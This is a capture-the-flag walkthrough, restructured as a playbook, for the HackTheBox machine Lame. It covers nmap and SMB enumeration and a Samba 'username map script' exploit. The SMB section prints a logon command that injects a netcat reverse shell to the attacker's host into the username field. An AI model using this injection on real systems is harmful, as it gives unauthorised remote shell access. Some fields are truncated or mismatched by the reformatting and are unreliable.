# Lame - Linux (Easy)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B2E28336F2EBCB00`
> Repository: darth-web/HackTheBox
> Original path: Lame/Readme.md
> Source: https://github.com/darth-web/HackTheBox/blob/6b3727180d967815cad4c88509526ae037cb87e2/Lame/Readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Lame was the first box to be released on HackTheBox and is a relatively easy box that is easily rooted with a standard Metasploit exploit, which I will explore towards the end. However staying in theme with practicing manual exploits in preparation for the OSCP, I will be prioritizing manual attack vectors for this box. This box throws a slight curve ball with a vulnerable VSFTPd server. However, it ends up being a rabbit hole as the server does not allow remote exploitation.

## Concept

Lame was the first box to be released on HackTheBox and is a relatively easy box that is easily rooted with a standard Metasploit exploit, which I will explore towards the end. However staying in theme with practicing manual exploits in preparation for the OSCP, I will be prioritizing manual attack vectors for this box. This box throws a slight curve ball with a vulnerable VSFTPd server. However, it ends up being a rabbit hole as the server does not allow remote exploitation.

## Objective

Reproduce the documented solution for Lame - Linux (Easy) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Port 445 SMB
- Post Exploitation

## Tools

nmap, netcat, python, file

## Phases

### enumeration: Enumeration

I started Enumeration with an Nmap scan to find open ports among the top 1000 ports and used the following command to launch my scan. This scan found Open Ports 21 (FTP), 22 (SSH), 139 & 445 (SMB)

```bash
sudo nmap -sC -sV -T4 -A $machine_IP -vv

-sC - Script Scan
-sV - Version Scan
-T4 - Timing Template
-A - Aggresive Scan Options
-vv - Verbosity level
```

### analysis: Port 445 SMB

Following FTP Enumeration, I moved onto Samba. I ran enum4linux which demonstrated that the /tmp directory could be potentially interesting. For reference, smbmap would provide the same output in this case. Following this, I re-ran Searchsploit against the version of Samba identified in the Nmap Scan. I settled on the Metasploit Command Execution 'Username map script' entry on ExploitDB. This exploit aims to create an SMB session with a username (my payload), password (a random 16 character stri

Documented artifact:
logon "./= `nohup nc -e /bin/sh $LHOST $LPORT`" - This allowed me to trigger a netcat shell

**Expected:** smbmap -H $machine_IP

**Fallback:** when logging in, which failed to work.

### exploitation: Post Exploitation

With how the box is configured, I automatically get a root shell - due to the difficulty rating of the box, Privilege Escalation (PrivEsc) is not required. Traversing through the file structure, I was able to obtain user and root flags. Running sudo -l allowed me to understand what the user could run as root. This tends to come in handy when identifying applications that can be run as the root user. Meanwhile, I used the following command to spawn an interactive terminal (tty) using Python

```bash
python -c 'import pty; pty.spawn("bash")'
```

## Source

- Repository: `darth-web/HackTheBox`
- Path: `Lame/Readme.md`
- Commit: `6b3727180d967815cad4c88509526ae037cb87e2`
- URL: https://github.com/darth-web/HackTheBox/blob/6b3727180d967815cad4c88509526ae037cb87e2/Lame/Readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
